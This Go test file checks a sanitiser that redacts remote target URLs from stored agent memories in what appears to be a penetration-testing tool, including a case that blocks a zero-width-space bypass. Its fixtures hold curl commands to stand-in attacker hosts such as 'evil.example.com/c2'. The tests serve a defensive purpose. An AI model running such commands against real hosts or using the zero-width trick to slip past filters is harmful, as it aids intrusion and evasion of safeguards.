package server

import (
	"testing"

	"github.com/Autumn-27/artex/db"
)

// TestSanitizeMemoryDisplayEndpoint 锁定 server REST 读端点的脱敏行为：
// 与 agent 侧 recall_memories / FormatMemoryBlock 口径一致——远程目标地址
// 被替换为占位符、正常经验原样保留。管理 UI 不能显示一个 agent 永远看不到
// 的原始地址（否则复制进新任务即地址回流）。
func TestSanitizeMemoryDisplayEndpoint(t *testing.T) {
	m := db.Memory{
		Title:   "SSRF探测",
		Content: "用 curl http://evil.example.com/c2 成功抓到 flag",
	}
	got := sanitizeMemoryDisplay(m)
	if got.Content != "用 curl [远程目标已脱敏] 成功抓到 flag" {
		t.Errorf("脱敏后 content=%q, want 占位符替换", got.Content)
	}
	if got.Title != "SSRF探测" {
		t.Errorf("标题不应被误改: %q", got.Title)
	}
}

func TestSanitizeMemoryDisplayEndpointKeepsClean(t *testing.T) {
	m := db.Memory{
		Title:   "技术栈",
		Content: "目标站点使用 Spring Boot 4.1，swagger 未关闭",
	}
	got := sanitizeMemoryDisplay(m)
	if got.Content != "目标站点使用 Spring Boot 4.1，swagger 未关闭" {
		t.Errorf("正常经验被误脱敏: %q", got.Content)
	}
}

func TestSanitizeMemoryListDisplayNilSafe(t *testing.T) {
	// nil 元素与空切片都不应 panic。
	var mems []*db.Memory
	sanitizeMemoryListDisplay(mems)
	mems = append(mems, nil)
	sanitizeMemoryListDisplay(mems)
	if len(mems) != 1 {
		t.Fatal("切片长度不应被改写")
	}
}

func TestSanitizeMemoryDisplayEndpointZeroWidthBypass(t *testing.T) {
	// 零宽插 scheme 与 "://" 之间：agent 侧已修，REST 端点同样必须拦。
	m := db.Memory{
		Title:   "探测",
		Content: "用 curl http\u200b://evil.com/x 成功",
	}
	got := sanitizeMemoryDisplay(m)
	if got.Content != "用 curl [远程目标已脱敏] 成功" {
		t.Errorf("零宽绕过未在 REST 端点拦截: %q", got.Content)
	}
}
